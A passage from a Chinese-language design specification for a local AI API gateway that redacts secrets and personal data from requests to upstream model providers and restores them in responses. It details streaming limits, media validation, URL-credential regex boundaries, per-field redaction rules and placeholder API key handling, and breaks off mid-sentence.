**关键性质与不变量**:

- **只有语义保持的改写才可自动执行**:响应还原只能恢复 agent 侧文本,
  不能撤回上游模型已经受到的语义影响,因此不能把误报当作「无害自愈」。
  出站动作按**字段上下文 × 命中置信度 × 档位**裁决:技术字段里的
  PatternPii / Heuristic 只观察不改写,具名 secret 仍令牌化;还原是兼容
  兜底,不是放宽检测的理由。Chat 链路的不可逆 `[REDACTED:category]`
  语义保留不动:两种场景(一次性外发 vs 持续往返)各有最优解。
- **令牌单行 alphabet `[A-Za-z0-9._@-]`**(spec §16-E4):多行令牌无法
  穿透 JSON 字符串的 `\n` 转义被逐字节还原。自动 PEM 令牌保留单行
  BEGIN/END 标记,以唯一的 `.` 结尾,使不同 PEM 令牌的首尾无法交叉重叠。
  标量恢复仍用字节滑窗,JSON/SSE 外壳只负责区分
  文本、工具参数和不透明 ID / name / signature / encrypted_content;
  不透明字段不作真值替换。SSE 的 event、id、retry 与注释逐字保留。
- **响应协议语境**:角色、结束原因、状态等结构枚举按 Chat choice/message、
  Anthropic message/block/delta、Responses response/item/event 等对象位置
  保留。工具业务载荷里的同名 role/status/type/signature 等仍正常恢复,
  不以字段名全局豁免。Anthropic thinking 的正文与签名(含 start/delta)、
  redacted_thinking.data 保持原值,保证工具往返的完整块未改。Chat 响应
  `message.audio` 和 `delta.audio` 中的 `id` 与 `data` 保持原值,
  音频转写继续恢复。opaque 只适用已知载体中的字符串/null,
  异常对象与额外字段仍扫描恢复。
- **Schema 与 compaction**:Chat、Responses 和 Anthropic 的工具参数 Schema
  与结构化输出 Schema 递归区分属性、定义、组合与数组子 Schema。能在同一
  Schema 核对的 `required` 属性名与本地 `$ref` 等结构引用按协议元数据扫描，
  仍检测具名 secret。本地 URI 片段先严格百分号解码，再按有效 JSON Pointer 查找目标。
  未声明属性名、外部或无法解析的引用按原分类扫描。
  Responses 回程复用结构分类。enum、const、default、examples、description
  等业务值及工具实际载荷中的同名字段照常处理。
  原生 Responses 的 compaction item 在出入站均保留 encrypted_content、id
  与 created_by 的字符串/null,异常对象、额外字段与业务同名字段继续扫描。
  这只覆盖既有原生 `/responses/compact` → `/responses` 往返,不扩展 ChatGPT
  精确路径闸或任何适配器白名单。
- 合法 Responses namespace 内的 function 描述和参数 Schema 按顶层工具载荷策略扫描。畸形组或成员按未知字段扫描，具名密钥继续走原规则。
- **SSE 恢复状态有界**:正文、拒绝、明文推理和音频转写等可恢复文本按协议、输出项
  与内容块隔离滑窗,跨事件判断完整令牌及其边界。终局快照独立恢复。单个未
  完成事件最多 1 MiB;待决载荷与文本/参数滑窗合计最多 1 MiB、最多 1024
  个待决事件、256 条活跃流。终局先收尾对应滑窗并释放已就绪的前序事件，再核算仍需等待的事件。就绪事件按重编码后的单事件 1 MiB 上限有序发送。
  恢复、用量及终局观察、协议适配均识别 CR、LF 和 CRLF，跨分片 CRLF 仍按一次换行处理。裸 CR 空行可及时交付，EOF 与终局仍依协议判定。流式请求的错标响应可在既有有界嗅探内识别无冒号的已知 SSE 字段，忽略字段、空行和注释可跨分片等待明确标记。
  新分片中若有全部令牌均不含的字节，可排除跨越该字节的未完前缀，完整匹配和边界照常判定。
  完整候选与严格前缀优先共用稀疏 trie，构建限 262145 个唯一状态与 16777216 次探测。
  后缀匹配由字典链接枚举，每个终结节点保存一个令牌身份。稠密后缀链增量更新可用左边界，跳过起点过晚的候选。大输入按 16 KiB 分批释放就绪前缀。
  超限时完整候选与严格前缀可以使用共享 KMP（单令牌，或最多 8 条且合计最多 16 MiB），也可以合并稀疏短令牌索引（单条最多 256 字节、合计最多 256 KiB）与长令牌索引。长令牌可以分成最多 8 组共享长前缀，每个分支最多 32 字节。各组共用 64 MiB 的 KMP 失败表预算，增量处理重叠前缀与完整匹配，另限制输入令牌字节、建表比较和分支总量。
  完整索引不可用时按 256 字节定长前缀分组。在 64 MiB 的分块压缩失败表总预算内，只有观察到完整定长前缀才启动相应公共前缀的增量跟踪。失败表只随实际匹配深度分块构建，发布的块由同一匹配表的各响应共享。冷块构建锁忙时本流走精确回退。活动组、未决分支和推进工作均有预算，超限时从当前未发窗口重建回退状态。启用跟踪后，左边界有效的完整公共前缀按新增字节收窄仍可延伸的令牌区间。分支失配后立即释放，完整匹配仍逐字节确认。常规回退从新分片和前 255 个未发送字节确认新补全的定长前缀，并按各组最大长度记录最晚可能终点。没有候选仍可延伸时跳过长前缀回退。其余情况继续有界比较，复用已证实的前缀。完整候选在核验原始字节前按尾字节、长度、指纹及左边界筛选。右边界待定时保存并复用已核对的候选。
  候选在通过左右边界后按起点最早、同起点最长选择。右侧语境未齐时保留候选。严格前缀只有在起点左边界有效时占用滑窗，较长前缀失效后仍保留有效的重叠前缀。内层 JSON 的反斜杠奇偶随滑窗增量维护。
  已发送前缀通过游标标记并摊销回收，增量状态同步裁剪到未发送后缀。
  参数闭合或对应内容、调用结束即释放。真值展开同样受输出预算
  约束;越界丢弃未发出的待决部分,发送既有协议错误终帧并记上游失败,
  不伪造 completed。失败/截断保留原终局语义,不补齐参数或成功事件。
- **vault 内存态**(D3 拍板):token → 真值 的还原索引只在网关进程
  内存。活跃池上限 4096 条,FIFO 淘汰的映射进入同容量(4096 条)恢复
  历史,仍参与既有占位符保护与响应还原。两级共用 32 MiB 原值与令牌
  字节预算，触及条数或字节上限时以 `kaya_gateway_vault_full` 拒绝
  新增。脱敏准备和还原快照校验一起提交，失败时撤销当次新增。
  冲突判定(同 token 不同真值、恢复边界可识别的包含 / 交叉重叠)在登记闸
  与最终还原快照校验同口径执行,包括通过恢复边界的纯标点交叉。
  批量快照按长度增量计算前后缀指纹，候选相同再比较原始字节。
  旧令牌表允许空替换抹除原值，空值本身不登记恢复映射。
  **不落盘、不进 debug dump**。重启后,再次出站的原始真值按当前格式
  生成令牌并重建映射。若响应引用的旧令牌仍无对应映射,则原样透传给
  agent。升级切换 PEM 令牌格式时,相同原始 PEM 会生成新令牌,升级前
  的自动 PEM 令牌无法通过重新提交原始 PEM 恢复映射。
- **请求脱敏扩展有界**：在 64 MiB 入站请求体上限之外，每个请求另有
  64 MiB 正向字节增量预算。每次实际替换逐次计入，包含重复命中、JSON
  转义或文本载体 base64 重编码带来的增加。较短替换不返还额度，未改写的
  历史文本不扣此预算。超限按入站协议返回 413 `kaya_gateway_request_expansion_limit`，
  撤销本次新增映射，零上游。长令牌在既有占位符保护、快照校验和响应还原
  中使用 NFA，保留原有精确边界和冲突校验。
- **拒绝畸形内容请求**：非空内容请求体不能解析为 JSON 时，网关按入站协议
  返回 400 `kaya_gateway_invalid_request_body`，错误体不回显请求内容，零上游。
  合法空体检索照常走原生路由。
- **用户令牌表落盘**(spec §14.4):用户手动维护的「真值 → 指定令牌」
  映射(小说人物替身表场景,优先级高于自动检测)存
  `~/.kaya/gateway/token-map.json`(0o600 原子写,设置 → 输出保护
  编辑,读写走 Tauri 命令不碰 localStorage)。与 D3 的自洽:vault 是
  **自动产物**(可经内容寻址重建,落盘徒增敏感面);用户令牌表是
  **用户主动创建的数据**(等同把文件放进 trusted root 的既有先例),
  不同性质不同处理。不进 debug dump,审计只记条数。启动监听前重新读取令牌表。
  文件缺失时使用空表，已有文件不可读或损坏时拒绝启动，修复后可在应用内重试。
- **失败动作按类别分档**(spec §6.6/§14.6;下列是**散文 / 未知字段**的默认动作,
  技术字段按本节的协议字段动作矩阵收敛):secret(PEM 块、厂商固定
  前缀 key、JWT、URL 凭据 `user:pass@`)与结构化 PII(邮箱 / 手机号 / 身份证 / 银行卡,银行卡
  带 Luhn 校验降误报)默认令牌化;**高熵兜底** Balanced 档默认只标记
  不改写(warn:响应头 `x-kaya-scrub: tokenized=0; warned=N` + app_log + 计数),
  Strict 档升为令牌化;Minimal 档只令牌化 secret 类。**网关档位是独立
  设置(2026-10-22 解耦,此前跟随 Chat 全局 ScrubLevel 做只读镜像):
  2026-11-02 起默认 Minimal(前端档位名 `strict`),只自动令牌化具名
  secret,PII 不自动改写**(避免拟真替身与协议字段误拦;Balanced /
  aggressive 仍可显式选择)。设置「输出保护」面板 select 直改;用户输入
  guard 固定 aggressive,工具输出默认 aggressive、可在「输出保护」调整,
  两者均独立于网关档。解耦迁移:旧 config 的档位值一律是 boot 推档
  artifact(从未可编辑),首个新版 init 一次性改写为当前默认档并置
  `scrub_level_decoupled` 标志;**已解耦的存量用户档位不被默认变更覆盖**。
  档位持久化在 `~/.kaya/gateway/config.json`。高熵兜底仍保留一条既有豁免(2026-10-14 复审
  收口,如实声明):>4KB 的超长字符串整段跳过(不 redact 不 warn,性能放大器
  同案收口)。**2026-10-26 起二进制载荷改走精确媒体校验**(spec §8,实现
  `gateway/pipeline/media.rs`),旧的「JSON key 落在 `data`/`url`/`image`/
  `image_url`/`file`/`file_data` 且值像 base64 即豁免」**通用承载键启发式已
  删除**:普通 `data` 字段不再享有任何特权,「任意文本 base64 化后借 carrier
  键绕过具名 secret 检测」的通道随之关闭。媒体豁免必须**同时**满足:① 路径
  是当前协议的**精确**图片 / 文档 / 音频 carrier(Anthropic `source.data` 且
  `source.type:"base64"`、Chat `image_url.url` / `input_audio.data`、Responses
  `input_image.image_url` / `input_file.file_data` / `input_audio.audio_data`,
  含 Responses 工具输出 `output[]` 中的同类部件)。豁免仅传给字符串叶:
  Chat 分别只认 `image_url.url` / `input_audio.data` / `file.file_data`;
  Responses 另兼容一层对象中的图片 `url|data`、文件 `file_data|data`、
  音频 `audio_data|data`。叶键下的对象/数组和额外键按 Unknown 扫描,
  不递归继承媒体豁免;② 声明互相一致(data URL
  的 MIME 前缀 × 兄弟 `media_type` / 音频 `format`(wav→audio/wav、
  mp3→audio/mpeg),声明值 trim + 小写;RFC 2397 的 scheme 与 `;base64,`
  标记大小写不敏感;没有声明即 fail-closed)。data URL 标记和 MIME 从前缀读取，
  畸形 URL 的载荷不会当作 MIME 复制。`format` 仅精确音频载体
  采集,其它业务 `format` 保持 Unknown,不提供声明也不制造冲突。缺少
  `format` 可由有效 MIME 声明;显式未知非空格式为 Unsupported,显式
  `format` / `media_type` 的 null、对象、数组、非字符串或空白值为 Invalid,
  不能被其它有效声明遮蔽。外层部件与单层载体合并所有声明,异常/已知冲突
  优先 Invalid,再判未知格式 Unsupported;声明错误不受载荷候选的长度/
  字符集筛选影响,部件退出即恢复声明状态。精确音频字符串叶无普通文本/
  远程 URL 语义,无条件进入严格媒体校验;短/空串、URL-safe 字符、换行或
  错误文件头不能退回文本路径。图片/文件仍沿用候选策略,远程图片 URL
  可按文本规则处理;③ base64 只用
  STANDARD / STANDARD_NO_PAD 明确形态(URL-safe `-` / `_`、中段 padding、
  尾位非零一律拒);④ 解码后的文件头与声明一致(PNG / JPEG / GIF / WebP /
  PDF / WAV / MP3;WAV 要求 RIFF/WAVE,MP3 要求**结构完整的 ID3v2 标签**
  (10 字节头、主版本 2/3/4、保留标志位为 0、synchsafe 大小;v2.4 footer 标志
  置位时另计 10 字节 footer,必须完整;标签之后若还有
  内容必须是合法 MPEG audio frame header)或合法 MPEG audio frame header);
  ⑤ 解码与扫描有界(复用请求体上限)。二进制用定长缓冲验证全部 base64，
  只留文件头和必要的 MPEG 帧头。满足即 **Preserve**:载荷逐字节
  不变,具名 secret / PII / 高熵规则都**不得扫 base64**。`text/*` 文本载体有界
  解码为 UTF-8 后按**散文语境**过动作矩阵:有改写时按原 engine 与原 data URL
  前缀重建(载体仍合法),无命中时保留原始 base64 逐字节不变。**不支持的类型**
  (其它 audio / video / octet-stream / 空 MIME 等)、**声明冲突**、**验证失败**
  (非法 base64 / magic 不符 / 非 UTF-8 文本载体)一律**结构化 400 拒绝且不转发上游**
  (固定哨兵 `kaya_gateway_invalid_inline_media` /
  `kaya_gateway_unsupported_inline_media`;错误体只有哨兵 + 一句固定英文说明,
  不含载荷原文 / base64 片段 / 解码文本;warn 级 app_log
  `gateway_inline_media_rejected` 只记 agent + 哨兵串)—— 绝不退化成对 base64
  字符流做随机片段替换。**检测盲区如实声明**:文件头验证只能阻止简单文本
  伪装,带有效图片 / PDF / 音频头的任意字节内部仍可能夹带敏感信息(二进制内容
  内部的文字不在文本 regex 覆盖范围内),「已验证文件头」≠ 绝对安全;未被识别为
  精确媒体的二进制载体仍按文本规则扫描。2026-10-24 起
  **仅在网关管线**另豁免公开协议 ID(`call_` / `toolu_` / `tool_` / `fc_` /
  `resp_` / `msg_` 前缀 + 至少 16 位 base64url 主体):这些 ID 是协议关联标识,
  不是凭据,只在高熵兜底命中后跳过(与档位无关:Minimal / Balanced / Strict
  三档一致);Chat scrub 与 TS 镜像不变。豁免**只对
  干净的协议 ID 生效**:`_` 是单词字符,带 `\b` 的具名规则在「协议前缀 +
  内嵌 secret」形态下起止两端都可能失配,因此豁免前先在 id body 上补扫同
  一批具名规则,且补扫覆盖 **body 内所有起止边界形态** —— 原样扫一遍(覆盖
  secret 从 body 起点开始 / `-` 分隔),body 含 `_` 时再以「`_` 视作词边界」的宽松模式扫
  一遍(文本与模式里的 `_` 同时替换成非单词哨兵,等价于把 `_` 当分隔符;覆
  盖 `call_x_gho_…` 与 `call_gho_…_x` 这类前后接 `_` 片段的形态)。具名
  secret / PII 命中优先,`call_sk-…` / `toolu_gho_…` / `resp_sbp_…` 等形态
  一律令牌化。裸 `sk-` 规则的前导边界改用后过滤(前一字节是字母 / 数字才拒
  绝)而非 `\b`,所以 `token_sk-…` 这类「`_` 后跟 key」的边界形态也命中。
  补扫使用请求共享候选预算，同一规则在全文和补扫中发现的精确相同区间只扣一次。
  body 可用完整长度参与补扫，各匹配互不重叠且总长 ≤ 文本长度。豁免以「该 body 确实进入补扫
  集合」为前提 —— 查不到即 fail-closed:既不豁免、也不降级成 Warned 放过,
  而是按可替换的密文 span 处理(2026-10-24 第三轮复审:此前的 256 字节上限
  会让超长 ID 里的具名 secret 在 balanced 档原样上行)。
- **URL 凭据(2026-11-25 引入,2026-11-26 二轮复审收敛边界与覆盖)**:
  Chat scrub 的 `password-in-url`(DB 协议)与 `url-credentials`(任意
  scheme)两条正则在 authority 内贪婪并回溯到最后一个 `@`;类别不变。
  通用规则的 username 取「普通 user」或「`//` + 可空 user」二选一:
  后者允许 `https://:pass@host` / `//:pass@host` 这类空用户名(与 DB
  协议规则一致),password 允许冒号和 `@` —— 多冒号 + `@` 密码
  (如 `https://user:pa:ss:word@final@host`)整个 userinfo 一次吞掉,
  不残留 `pa` 之类前缀。修复前密码含 `@` 时只遮到第一个 `@` 之前,
  剩余密码与主机一起泄漏。
  **密码段边界 = userinfo 非法 / 结构歧义字符**(两侧逐字镜像):
  `/`、空白、`"`、反斜杠、`{` `}`;DB 协议规则
  额外允许 `[` `]`(`://` 锚定,正则不会以 placeholder 内部为起点),
  通用规则仍把 `[` `]` 当边界(防 `[REDACTED:...]` placeholder 一侧
  被吞)。**RFC 3986 合法 sub-delims(`! $ & ' ( ) * + , ; =`)与
  unreserved(`- . _ ~`)不再当边界**:上一版把它们排除在外,导致
  `postgres://app:p,ss@host` / `https://user:p&ss@host` / `p(1)` /
  `p;ss` 这类合法密码**整条 URL 零脱敏**(比过度脱敏严重得多,二轮
  复审 B4)。`^` `|` `` ` `` `<` `>` 也已恢复进段内(三轮复审 m-c):
  它们既不是 JSON 结构字符,也不是 host / path 分隔符,当边界同样会让
  base 已覆盖的密码整条漏掉;`username` 必须同族恢复,否则 plain 分支
  会从用户名后缀起跑、把 `user^` 之类前缀留在明文。`?` `#` 也不当边界:
  它们属于 authority 之后的 query / fragment,保守吞入不丢 path
  (`postgres://app:P@ss?w0rd@host` 整段消失)。
  `"` 单独即可阻断 minified JSON 跨字段;无引号 CSV / 单引号串的
  `,` `'` 是合法 sub-delims,相邻单元格可能被一并吞入 —— **过度脱敏,
  方向安全,绝不泄漏密码**。
  **`PASS+@` 至少一字符**:空密码不是凭据。`cc:@alice` / `To:@team` /
  `https://user:@host` / `//a:@b` 一律不脱敏(二轮复审 B5;TS 线性
  扫描器曾把终结符 `@` 误当密码字符而多遮,现已与共享正则逐字对齐)。
  **裸 userinfo 保留 base 覆盖**(二轮复审 B6):base 的 `USER:PASS@` 里
  `:` 可由 scheme 提供,`https://user@example.com/x` 一直被脱敏;上一版
  收紧 username 后丢失。现在有独立分支 `SCHEME://USER+@`(USER 非空、
  不含 `:` `@` `/`),span 与 base 一致:从 scheme 起、含 `://user@`,
  于是 `https://user@example.com/x` → `[REDACTED:url-credentials]example.com/x`、
  `http://token@localhost:8080` / `ssh://git@github.com:22/org/repo.git`
  同形恢复。普通 `user:pass@` 的既有 span 不变。
  **边界如实说明(不宣称完整覆盖)**:`/`(通用规则还有 `[` `]`)仍是
  authority 边界,含这些未编码字符的密码与有效 host / path 在语法上
  **本质不可区分** —— `https://user:p@ss/x@host` 的合法解析就是
  userinfo `user:p@` + host `ss` + path `/x@host`。因此这类输入只脱敏到
  authority 边界(`[REDACTED]ss/x@host`),`/` 之后的内容按 host / path
  原样保留;这不是"看似已脱敏"的假象,而是 RFC 3986 的解析结果。需要
  完整覆盖时请 percent-encode(`@`→`%40`,`/`→`%2F`)。**不要**为了遮
  畸形密码无条件吞 path:那会破坏有效 URL 的边界。
  **另一类边界不是语法歧义,而是结构字符**:`"`、反斜杠、`{` `}` 仍
  不属于密码段 —— `"` 用来阻断 minified JSON 跨字段,`{` `}` 用来阻断
  对象边界,反斜杠是 JSON / 转义结构字符。未编码密码含这些字符时**不
  保证完整覆盖**(建议 percent-encode);它们与 `/` 的「authority 本质
  歧义」是两回事,不要混为一谈。
  另一处已知取舍:不含 path 的 URL 若 query / fragment 里还有 `@`
  (`https://user:pass@host?email=a@b`),主机段会被一并吞入 —— 过度
  脱敏,方向安全,不泄漏(夹具锁定该行为)。
  **适用范围**:`scheme://user:pass@` 与 `scheme://user@` 才是 authority;
  `http:/user@host`(单斜杠)没有 authority,不在覆盖范围。
  **网关与回溯**:同一套规则进入网关规则表(`gateway_rules()`,secret
  区末尾、PII 之前,password-in-url 先于 url-credentials),Generic 形状、
  默认脱敏、无后过滤;Minimal / Balanced / Strict 三档均令牌化,令牌可
  由 `TokenRestorer` 逐字还原。URL 凭据令牌紧邻主机,网关按既有「实际
  产生的完整标识符」登记恢复单元(令牌 + 主机),上行只有令牌、回程
  逐字还原(2026-11-26 复审 M4 端到端测试)。**嵌入标识符的既有占位符
  按既有单元扩展精确往返**:`https://<既有占位符>@host` 里的占位符紧邻
  `@`+字母,按 `has_token_boundaries` 属于更长标识符,不进独立受保护
  span;URL 规则按既有设计把它连同 host 登记为扩展恢复单元 —— 上行只有
  新 Generic token(无真值、无原 userinfo),下行用该单元逐字还原客户端
  原文。这与 `token_fragment_inside_longer_e4_string_is_not_shielded` /
  `embedded_user_mapping_round_trips_whole_identifier_units` 同一既有
  语义,不是泄漏,也不额外 fail-closed。真正**跨恢复边界**的部分重叠
  (凭据 span 与独立占位符真实交叠,如 `postgres://app:<占位符>:tail@db`)
  仍以 `ProtectedSecretOverlap` fail-closed。
  **Chat 侧回溯**:JS 回溯引擎在冒号密集输入上对「任意起点 + 无界密码段」
  二次回溯(实测 64 KiB ≈ 1.4 s、128 KiB ≈ 5.8 s),TS 生产路径改走线性
  扫描器 `scanUrlCredentials`(语义与共享 regex 逐字等价:手写 corpus +
  固定种子 5 万例差分模糊,长度 ≤32,无随机种子 / 无墙钟阈值),Rust
  regex 是自动机实现本身线性。扫描路径按 span 应用 `filter`(不再静默
  绕过)。
- **协议字段感知的动作矩阵(2026-10-26,spec §5/§6)**:出站令牌化不再「整段文本一律同档处理」——
  网关按**入站协议**(Anthropic / OpenAI Chat / OpenAI Responses)给每个字符串算出字段
  上下文(散文 / 代码或工具载荷 / 工具结果 / 协议元数据 / 签名思考 / 内联媒体 / 未知),再按
  「内容类型 × 命中置信度 × 档位」裁决动作。命中分四档置信度:**具名 secret**
  (厂商固定前缀 key、JWT、PEM、用户显式令牌表)、**已校验 PII**、**形态 PII**、
  **高熵兜底**。
  - **进入文本扫描的具名 secret 在所有字段类型与所有档位一律令牌化** —— 协议元数据与工具载荷
    **不是**具名 secret 的绕过面;下文精确 opaque 字段与已验证二进制载体不进入文本扫描;
  - **已校验 PII**(18 位身份证通过 GB11643 校验位 **且** 第 7–14 位是合法日历
    日期;银行卡号已过 Luhn 且未落入 epoch-ms / 公开测试卡排除项):**不因出现
    在工具字段而放行** —— 散文里 balanced / strict 令牌化,**工具载荷 / 工具结果
    里同样令牌化**(真实卡号不该因为出现在工具结果里就原样上行);Minimal 档
    一律不改写;
  - **形态 PII**(普通邮箱 / 手机号 / 未通过校验位或日期门的 17–19 位数字串,以及
    被 epoch-ms 排除的 credit-card 候选):散文 / 未知字段里 balanced / strict
    令牌化 —— **散文 Balanced 下的低置信 id-cn 是唯一例外,只观察不改写**
    (`prose_low_confidence_id_cn_observed`:无效形态误伤面大);**工具载荷 /
    工具结果里只观察不改写**(记一条 warn 命中)—— 此前这些字段里的手机号片段
    会被改写,直接破坏函数入参 JSON 与工具结果;需要保护真实 email / phone 时
    用**用户显式令牌表**;
  - **数值精度与公开夹具**(2026-10-26 落地,spec §9):纯 13 位且落在
    2001-01-01 – 2035-12-31(Unix 毫秒)的候选不令牌化,记
    `epoch_ms_excluded`(全档全字段)。银行卡候选以最后一个数字结束,尾随
    空格和连字符不参与时间戳判断。带标准版本与 variant 的完整 UUID,其内部
    的局部数字串不作为银行卡命中。公开支付测试卡常量与 RFC 保留文档域名
    (`example.com` / `net` / `org`,`.invalid` / `.test` / `.example` 结尾)精确
    命中即 Preserve(`public_fixture_preserved`)—— 清单只含公开常量、不做模糊
    匹配,**用户显式令牌表条目永不豁免**。AWS IAM 官方文档的 access key ID
    示例 `AKIAIOSFODNN7EXAMPLE` 同属精确公开夹具(包括 entropy 规则看到同一
    字符串时);相似 AKIA 形态值与 secret access key 均不豁免;
  - **高熵兜底**:散文 / 未知字段 balanced / minimal 只标记、strict 令牌化;**工具
    载荷 / 工具结果里所有档位只观察**(严格档也不再改写技术字段里的高熵标识符,
    不以破坏协议结构为代价);
  - **协议元数据**(`id` / `type` / `name` / `tool_call_id` 等):PII 与高熵命中
    **一律不改写**(此前 `tool_call_id` 里酷似手机号的片段会被改掉,上游直接
    报错)。Chat 的 assistant `audio.id`、Anthropic 的 `type=file` 图片或
    文档来源 `file_id`、Responses `input_image.file_id` 字符串、与本请求工具声明一致的具名选择标识也按元数据扫描；异常对象与业务同名字段仍按未知内容扫描。
    网关直接把已解析的顶层 `kaya/` 模型
    别名换为上游模型名,该本地别名不生成隐私命中,正文和嵌套同名字段仍扫描。
  - **工具定义**(Chat `tools[].function.parameters`、Anthropic
    `tools[].input_schema`、Anthropic `server_tool_use.input` 等)属**技术载荷**:
    schema 里的示例值只观察不改写;
  - **内联媒体**(精确图片 / 文档 / 音频 carrier 路径,含 Responses 真实 wire 的
    字符串形态 `input_image.image_url` / `input_file.file_data` /
    `input_audio.audio_data`;`function_call_output.output[]` /
    `custom_tool_call_output.output[]` 中的同类部件也走精确媒体路径,文本部件仍是
    ToolResult):路径、声明、base64 形态与文件头全部通过校验后**载荷逐字节 Preserve**,
    PII / 高熵 / 具名 secret 规则都**不扫 base64**;校验失败按上文精确媒体口径结构化
    400(不退化成改写);
  - **协议完整性字段(2026-11-02)**:Responses `reasoning.id` /
    `reasoning.encrypted_content` / `previous_response_id` / `conversation`、Anthropic
    `thinking.signature` / `redacted_thinking.data` 是**绑定、签名或服务端历史引用的
    不透明数据**,仅字符串标量(及空值)在任何档位都不按文本规则扫描、逐字节上行;
    `conversation` 对象仅字符串 `id` 享有此豁免,额外字段与错误类型的对象 / 数组仍按未知字段扫描。
    Responses 请求的 `input[]` 中,`type=agent_message` 项须有字符串 `author`
    与 `recipient`,其 `content[]` 内 `type=encrypted_content` 部件只保留
    `encrypted_content` 的字符串/null。相邻明文、额外字段、异常结构和其它载体
    中的同名字段仍按原分类扫描。
    `function_call_output` 与 `custom_tool_call_output` 有字符串 `call_id` 时,
    其 `output[]` 中同种加密部件按同一规则保留。有效 `function_call` 的
    `encrypted_function_args` 纯字符串数组请求侧按协议元数据扫描,响应侧保持原值。
    `custom_tool_call` / `custom_tool_call_output` /
    `item_reference` 的 `id` / `call_id` / `input` / `output` 按既有
    `function_call` 同义分类。JSON object key 若命中具名 secret,无法在不破坏
    结构的前提下改写,整请求以 `kaya_gateway_protocol_integrity` **400 拒绝
    (零上游)**,不静默放行。
  - **签名思考完整往返(2026-11-04)**:Anthropic `messages[].content[]` 的直接
    内容块,仅当消息 `role` 精确为 `assistant`、块 `type` 为 `thinking`、
    `thinking` 是字符串且 `signature` 是非空白字符串时,正文与签名在
    Minimal/Balanced/Strict 均原样保留。正文完全跳过脱敏,包括具名 secret、
    PII、显式令牌表和已有替身,不新增 vault 映射、恢复引用、隐私命中或明细。
    **网关只识别协议位置与类型、不验证签名或上游来源**;符合形态的正文即使
    含敏感值也原样上行,这是为保留签名历史而明确接受的隐私例外。
    保证解码后的字符串值逐字不变,JSON 仍由既有管线序列化。
    额外字段、错误类型正文、缺失/空白/错误类型签名、其它 role、工具参数、
    嵌套工具结果与其它协议同名对象不获得该正文豁免;不合格签名块的正文若需
    改写仍整请求拒绝并记零内容诊断。JSON key 的完整性检查照常执行。
  - **未知字段**:保持与本节前述档位一致的旧语义(不因新增字段绕过 secret 检测)。
  **Minimal 档在任何字段都不自动改写 PII**(散文 / 工具载荷 / 工具结果都一样)——
  与「只跑 secret 类」的既有口径一致;因此 Minimal 下工具字段的 PII 命中是
  「观察」而不是「令牌化」,统计口径勿与 balanced / strict 混读。
  **网关默认档为 Minimal(前端档位名 `strict`;2026-11-02)**:新安装与未显式
  选择过档位的配置只自动拦截具名 secret,PII 不自动改写;已持久化的用户档位
  不被默认变更覆盖。前端档位名与 Rust 枚举语义相反,未知值仍回落最激进档。
  **响应恢复作用域(2026-11-02)**:只恢复**本请求实际引用或新生成**的 token;
  仅当 Responses 请求携带非空字符串 `previous_response_id`、非空字符串
  `conversation`,或含非空 `id` 的 conversation 对象时,才因服务端历史可能引用
  请求体外的旧 token 而保留完整历史映射;`null`、空字符串、错误类型或空对象不开启。
  请求引用收集与响应恢复共享同一边界:字母数字直接相连,或经 `._@-` 连接到另一侧
  字母数字,视为更长标识符而不恢复;独立句号、Markdown 下划线、独立连字符等句读
  不阻止恢复。流式右侧尚未写出的字节会作为真实上下文参与判断,不把 safe prefix
  末尾伪装成 EOF;JSON / SSE 载体按解码后的 `\n` / `\uXXXX` 等字符判断边界,
  内层参数 JSON 不会从转义序列内部开始匹配令牌，跨分片也适用。已核验的长令牌严格前缀
  只检查新到的字节，失配或补全时回到完整匹配。长前缀候选按实际比较的字节计入预算，
  预算耗尽时暂留未判定候选。真值按 JSON 字符串转义写回,
  PEM 等多行真值不会破坏响应帧;HTTP 层已剥离上游 `content-length`,变长恢复
  不会截断响应。
  命中记录额外携带**字段路径(RFC6901 JSON pointer)/ 内容类型 / 置信度 / 决策
  短码**,只进本地隐私明细通道(§8.4);请求事件与日志仍零内容。
- **未知路径默认透传 + 标记**(D8/E1 拍板):端点白名单外的路径默认
  透传 + warn 级 app_log + 审计计数(fail-closed 全拒会打断 agent
  功能——count_tokens 被拒则 auto-compact 失灵);设置「输出保护」区块的
  独立开关可切 strict 拒绝,**不随 ScrubLevel 联动**。内容承载端点
  (含 `/v1/messages/count_tokens` 等)一律过 hook 管线,元数据端点
  (`/v1/models` 等)直通。
- **占位符与 key 不变量**(spec §7.1/§15.2):网关形态下 agent 配置
  文件里的 api_key 是 per-agent 随机占位 token
  (`kayagw_<agent_id>_<random>`),model 是 `kaya/<slug>` 自描述别名
  (slug 定格不可变;2026-10-16 供应商分层起为模型级,缺失回退
  `kaya/<legacy_entry_id>` → `kaya/<provider_id>`;绑定丢失时可经 adoption
  重建绑定)。已验证占位 token 只保留 Agent 身份、兼容绑定路由和 Codex
  专用能力;2026-11-26 起它不再是入站准入条件。缺失、未知或任意非占位
  token 均由内容请求按入站协议与 alias 在完整 catalog 内唯一选路;缺 model、
  裸名、未知 / 跨族 / 歧义别名结构化 400 且零上游,审计与用量身份固定为
  `unauthenticated`。`/v1/models` 对已验证 token 按绑定协议自答,无 token
  使用 OpenAI Chat 目录;无已验证 token 时不使用任何绑定路由,`strict_unknown=true`
  的未知路径优先于无 token `CatalogOnly` 非内容拒收返回 403
  `kaya_gateway_unknown_path`,而 `strict_unknown=false` 的未知直通以及非自答
  Metadata(如 `POST /v1/models`)返回结构化 404 `kaya_gateway_no_route`,
  不猜上游,与本机是否存在其它绑定无关。
  **占位 token 与别名绝不出网关**(注入后硬断言,对齐
  CC Switch「PROXY_MANAGED must not be sent upstream」);真实 key 只存
  keychain 与网关进程内存——**网关启用期间,被绑定条目的 key 驻留
  网关进程内存**(此前 key 只在写配置 / 探测时瞬态读出);2026-10-14
  起(Phase 1.6,全量目录 + 按请求选路)内存快照扩为持有**全量**库
  条目的 key(原为仅绑定条目),仍仅内存态、不落盘、绝不出网关进程。kaya-core
  不碰 keychain 的分层纪律不破:网关核心的条目 / key / 绑定全部来自
  壳层推送的内存快照,不自己读库文件、不读 keychain。入站只绑
  127.0.0.1;任意入站 Authorization / x-api-key 都在上游发送前剥离,
  真实上游凭据只能来自当前路由快照。
- **OAuth 凭据在网关侧的同一组不变量(2026-10-17,Phase 3 Task 6)**:
  OAuth provider 接入的 agent 配置与 api_key 形态**逐字相同**——仍是
  per-agent 占位 token + `kaya/<slug>` 别名,**OAuth access token /
  refresh token 永不落 agent 配置文件**。网关快照里放的是壳层解析后的
  bearer(`resolve_bearer`:keychain token 包 / `AuthRuntime` 内存缓存;
  sync 推送零网络,可 await 的触发点才做临期刷新),路由显式携带认证
  scheme——OAuth 一律 `Authorization: Bearer`(api_key + anthropic 族仍
